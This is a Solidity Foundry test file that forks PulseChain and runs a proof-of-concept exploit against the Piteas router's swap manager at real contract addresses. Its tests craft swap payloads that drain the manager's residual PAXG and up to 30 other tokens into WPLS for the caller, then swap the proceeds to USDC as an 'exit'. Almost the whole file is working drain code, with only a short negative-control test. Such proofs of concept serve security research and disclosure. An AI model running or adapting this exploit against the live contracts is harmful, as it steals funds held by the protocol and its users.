// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function deal(address, uint256) external;
    function prank(address) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IPiteasRouter {
    struct Detail { address srcToken; address destToken; address payable destAccount; uint256 srcAmount; uint256 destMinAmount; }
    function swap(Detail memory detail, bytes calldata data) external payable returns (uint256);
}
interface IUniV2 {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory amounts);
}
interface ISwapManager { function swap(bytes calldata data) external payable; }

contract PiteasFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_string(string key, string val);

    uint256 constant PIN = 28435113;
    address constant ROUTER = 0x6BF228eb7F8ad948d37deD07E595EfddfaAF88A6;
    address constant SM = 0x58aB37D02696A481E2e5b5779967F3F4d237baA9;
    address constant WPLS = 0xA1077a294dDE1B09bB078844df40758a5D0f9a27;
    address constant PULSEX = 0x165C3410fC91EF562C50559f7d2289fEbed552d9;
    address constant PAXG = 0x38a3D6C44CFc5FB66cCe59185ef3399f1D750A4c;
    address constant USDC = 0x15D38573d2feeb82e7ad5187aB8c1D52810B1f07;
    struct Step { address target; bytes data; }

    function setUp() public {
        vm.createSelectFork(vm.envString("PLS_RPC"), PIN);
    }

    function _sweep(address token, uint256 bal) internal returns (bool ok, uint256 gained) {
        address[] memory path = new address[](2); path[0] = token; path[1] = WPLS;
        uint256 expected;
        try IUniV2(PULSEX).getAmountsOut(bal, path) returns (uint256[] memory amts) { expected = amts[1]; } catch { return (false, 0); }
        if (expected == 0) return (false, 0);
        Step[] memory steps = new Step[](1);
        steps[0] = Step({target: PULSEX, data: abi.encode(bal, token, WPLS)});
        bytes memory payload = abi.encode(WPLS, expected, block.timestamp + 1000, steps);
        uint256 beforeW = IERC20(WPLS).balanceOf(address(this));
        uint256 smBefore = IERC20(token).balanceOf(SM);
        try IPiteasRouter(ROUTER).swap(
            IPiteasRouter.Detail({srcToken: WPLS, destToken: WPLS, destAccount: payable(address(this)), srcAmount: 1, destMinAmount: 1}),
            payload
        ) returns (uint256) {
            uint256 afterW = IERC20(WPLS).balanceOf(address(this));
            gained = afterW - beforeW;
            ok = gained > 0;
            if (smBefore > 0) emit log_named_uint(string.concat("swept_", _short(token)), gained);
        } catch {
            return (false, 0);
        }
    }
    function _short(address a) internal pure returns (string memory) {
        bytes memory s = new bytes(8);
        bytes memory h = bytes("0123456789abcdef");
        uint160 v = uint160(a) & 0xffffffff;
        for (uint i; i < 8; i++) { s[7-i] = h[v & 0xf]; v >>= 4; }
        return string(s);
    }

    function test_fresh_paxg_exploit_and_exit() public {
        uint256 residual = IERC20(PAXG).balanceOf(SM);
        emit log_named_uint("pin", PIN);
        emit log_named_uint("sm_paxg_before", residual);
        emit log_named_uint("sm_pls_before", SM.balance);
        require(residual == 786107203172191, "PAXG residual changed");
        vm.deal(address(this), 1);
        IERC20(WPLS).deposit{value: 1}();
        IERC20(WPLS).approve(ROUTER, type(uint256).max);
        IERC20(WPLS).approve(PULSEX, type(uint256).max);
        address[] memory path = new address[](2); path[0] = PAXG; path[1] = WPLS;
        uint256 expected = IUniV2(PULSEX).getAmountsOut(residual, path)[1];
        emit log_named_uint("paxg_quote_wpls", expected);
        Step[] memory steps = new Step[](1);
        steps[0] = Step({target: PULSEX, data: abi.encode(residual, PAXG, WPLS)});
        bytes memory payload = abi.encode(WPLS, expected, block.timestamp + 1000, steps);
        uint256 wBefore = IERC20(WPLS).balanceOf(address(this));
        uint256 routerWBefore = IERC20(WPLS).balanceOf(ROUTER);
        IPiteasRouter(ROUTER).swap(
            IPiteasRouter.Detail({srcToken: WPLS, destToken: WPLS, destAccount: payable(address(this)), srcAmount: 1, destMinAmount: 1}),
            payload
        );
        uint256 gained = IERC20(WPLS).balanceOf(address(this)) - wBefore;
        emit log_named_uint("attacker_wpls_gain", gained);
        emit log_named_uint("sm_paxg_after", IERC20(PAXG).balanceOf(SM));
        emit log_named_uint("sm_pls_after", SM.balance);
        emit log_named_uint("router_wpls_delta", IERC20(WPLS).balanceOf(ROUTER) - routerWBefore);
        require(IERC20(PAXG).balanceOf(SM) == 0, "PAXG not drained");
        require(gained == expected - 1, "unexpected gain");
        // exit WPLS -> USDC via PulseX
        uint256 usdcBefore = IERC20(USDC).balanceOf(address(this));
        address[] memory epath = new address[](2); epath[0] = WPLS; epath[1] = USDC;
        uint256[] memory usdcQuote = IUniV2(PULSEX).getAmountsOut(gained, epath);
        emit log_named_uint("wpls_to_usdc_quote", usdcQuote[1]);
        IUniV2(PULSEX).swapExactTokensForTokens(gained, 0, epath, address(this), block.timestamp + 1000);
        uint256 usdcOut = IERC20(USDC).balanceOf(address(this)) - usdcBefore;
        emit log_named_uint("attacker_usdc_out", usdcOut);
        require(usdcOut > 0, "no exit");
    }

    function test_fresh_sweep_all_tokens_and_bound() public {
        address[30] memory toks = [
        0x4C9d5672Ae33522240532206Ab45508116daF263,
        0x4C450b3C2b89a2DAbE5A3eE39FF475134A30d665,
        0x510c547318032275e41D1362A465783320d8152f,
        0x1D177CB9EfEEa49A8B97ab1C72785a3A37ABc9Ff,
        0x36941b2aef173ccbf929C1d116785705143a514C,
        0x1d841B34F23712c25dab430cA27Dd64b7F9FEA8e,
        0xBbea0fe1F2280E81C17E21256160895301CC1Ad4,
        0x1e81026D34F2202E63D8Acf1a295de35D4124c69,
        0x5F16F6c242e038437a7ba3C903DFeDB747Db4A5c,
        0x063E79CF6A555dac9033EAa3c61A8f02F1020759,
        0xec03E43e21B337F60F6a63944bC7b61B531c035F,
        0xA1198e47Ac3D89903D7eCFd04a14b8Bfd72d7B03,
        0xCC30A51480393A7fc537A6616291984d7e9Ea183,
        0xB528AFfc72Dfc7Da5d3184C4e233Fc9fc156c4E0,
        0x6df9CD07BF067b42A700dc679bD9325Ff61Da8f3,
        0x09FC51B8A172aD8a879172727e1134C675853DC3,
        0xbeF60dB7a8e370364D6D610cB1cdA91e76f7FbBC,
        0xcB1C38d47732031150D31566Ec7F4298A7Dc50cD,
        0xbbeA78397d4d4590882EFcc4820f03074aB2AB29,
        0x38a3D6C44CFc5FB66cCe59185ef3399f1D750A4c,
        0xB333F065E8dE22E226272fA8fD430Acf9EcE10A4,
        0x483287DEd4F43552f201a103670853b5dc57D59d,
        0x6E1De1e0bC3Ff2FD2072304E977f3193C3EB08aF,
        0xb75708B81BC78006D56B9CE7485a9256226E0437,
        0xe3B3f5F95d263edc6A5e3D4b7314728A390a4342,
        0xaf1EfD88115a90676f8EEef01C88b0C49F3e8e8b,
        0x518076CCE3729eF1a3877EA3647a26e278e764FE,
        0x1C81b4358246d3088Ab4361aB755F3D8D4dd62d2,
        0x5Ee5bf7ae06D1Be5997A1A72006FE6C607eC6DE8,
        0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84
        ];
        vm.deal(address(this), 1);
        IERC20(WPLS).deposit{value: 1}();
        IERC20(WPLS).approve(ROUTER, type(uint256).max);
        IERC20(WPLS).approve(PULSEX, type(uint256).max);
        uint256 totalGain;
        uint256 okCount;
        for (uint i; i < toks.length; i++) {
            uint256 bal = IERC20(toks[i]).balanceOf(SM);
            if (bal == 0) continue;
            (bool ok, uint256 g) = _sweep(toks[i], bal);
            if (ok) { totalGain += g; okCount++; }
            else emit log_named_string("sweep_failed", _short(toks[i]));
        }
        emit log_named_uint("tokens_swept_ok", okCount);
        emit log_named_uint("total_wpls_gained_all", totalGain);
        address[] memory epath = new address[](2); epath[0] = WPLS; epath[1] = USDC;
        uint256 usdcOut;
        if (totalGain > 0) {
            uint256 usdcBefore = IERC20(USDC).balanceOf(address(this));
            IUniV2(PULSEX).swapExactTokensForTokens(totalGain, 0, epath, address(this), block.timestamp + 1000);
            usdcOut = IERC20(USDC).balanceOf(address(this)) - usdcBefore;
        }
        emit log_named_uint("total_usdc_out_all", usdcOut);
        require(totalGain < 700_000e18, "unexpectedly >700k WPLS");
    }

    function test_negative_controls() public {
        uint256 bal = IERC20(PAXG).balanceOf(SM);
        // direct SM call from non-router must revert
        Step[] memory steps = new Step[](1);
        steps[0] = Step({target: PULSEX, data: abi.encode(bal, PAXG, WPLS)});
        bytes memory payload = abi.encode(WPLS, 1, block.timestamp + 1000, steps);
        (bool ok,) = SM.call(abi.encodeWithSelector(ISwapManager.swap.selector, payload));
        emit log_named_uint("direct_sm_call_ok", ok ? 1 : 0);
        require(!ok, "direct SM call should revert");
        // unknown target rejected
        steps[0] = Step({target: address(0xBEEF), data: abi.encode(bal, PAXG, WPLS)});
        payload = abi.encode(WPLS, 1, block.timestamp + 1000, steps);
        (bool ok2,) = ROUTER.call(abi.encodeCall(IPiteasRouter.swap, (
            IPiteasRouter.Detail({srcToken: WPLS, destToken: WPLS, destAccount: payable(address(this)), srcAmount: 0, destMinAmount: 0}), payload)));
        emit log_named_uint("unknown_target_ok", ok2 ? 1 : 0);
        require(!ok2, "unknown target should revert");
        require(IERC20(PAXG).balanceOf(SM) == bal, "state changed in negative control");
        // router pre-existing WPLS protected: router swap with tiny swap cannot withdraw its huge balance
        emit log_named_uint("router_wpls_balance", IERC20(WPLS).balanceOf(ROUTER));
    }
}
